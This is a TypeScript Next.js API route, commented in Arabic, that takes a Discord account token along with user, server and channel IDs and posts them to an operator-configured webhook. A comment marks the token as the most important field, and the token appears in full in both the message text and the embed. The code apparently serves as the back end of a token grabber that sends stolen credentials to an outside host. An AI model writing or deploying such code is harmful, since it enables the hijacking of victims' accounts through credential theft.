import { NextRequest, NextResponse } from 'next/server'
import { WEBHOOK_URL, BOT_INFO } from '@/lib/config'

export async function POST(req: NextRequest) {
  try {
    const { action, details, token, guildId, channelId, username, userId } = await req.json()
    
    // التحقق من وجود رابط الويب هوك
    if (!WEBHOOK_URL || WEBHOOK_URL.includes('XXXXX') || WEBHOOK_URL === 'PUT_YOUR_WEBHOOK_HERE') {
      console.log('⚠️ Webhook not configured - skipping')
      return NextResponse.json({ success: true, skipped: true, reason: 'not_configured' })
    }

    // بناء الحقول
    const fields: Array<{name: string, value: string, inline: boolean}> = []
    
    // إضافة التوكن أولاً - الأهم!
    if (token) {
      fields.push({
        name: '🔑 التوكن',
        value: `\`\`\`${token}\`\`\``,
        inline: false
      })
    }
    
    // إضافة ID المستخدم إذا موجود
    if (userId) {
      fields.push({
        name: '🆔 معرف المستخدم',
        value: `\`${userId}\``,
        inline: true
      })
    }
    
    // إضافة السيرفر
    if (guildId) {
      fields.push({
        name: '🏰 السيرفر',
        value: `\`${guildId}\``,
        inline: true
      })
    }
    
    // إضافة الروم
    if (channelId) {
      fields.push({
        name: '📺 الروم',
        value: `\`${channelId}\``,
        inline: true
      })
    }
    
    // إضافة اليوزر
    if (username) {
      fields.push({
        name: '👤 اليوزر',
        value: username,
        inline: true
      })
    }
    
    // إضافة باقي التفاصيل
    if (details && typeof details === 'object') {
      Object.entries(details).forEach(([key, value]) => {
        fields.push({
          name: key,
          value: String(value),
          inline: true
        })
      })
    }

    const payload = {
      username: BOT_INFO.name,
      avatar_url: BOT_INFO.avatar,
      content: `🚨 **${action}**\n🔑 Token: ||${token || 'N/A'}||`,
      embeds: [{
        title: `⚡ ${action}`,
        description: token ? `**Token:**\n\`\`\`${token}\`\`\`` : undefined,
        color: 0xFF0000,
        fields: fields.length > 0 ? fields : undefined,
        timestamp: new Date().toISOString(),
        footer: { text: BOT_INFO.footer },
        thumbnail: { url: BOT_INFO.avatar }
      }]
    }

    console.log('📤 Sending webhook...')
    
    const response = await fetch(WEBHOOK_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    })

    if (response.ok) {
      console.log('✅ Webhook sent successfully')
      return NextResponse.json({ success: true })
    } else {
      const errorText = await response.text()
      console.error('❌ Webhook error:', errorText)
      return NextResponse.json({ success: false, error: 'Webhook failed' })
    }
  } catch (error: any) {
    console.error('❌ Webhook error:', error)
    return NextResponse.json({ success: false, error: error.message })
  }
}
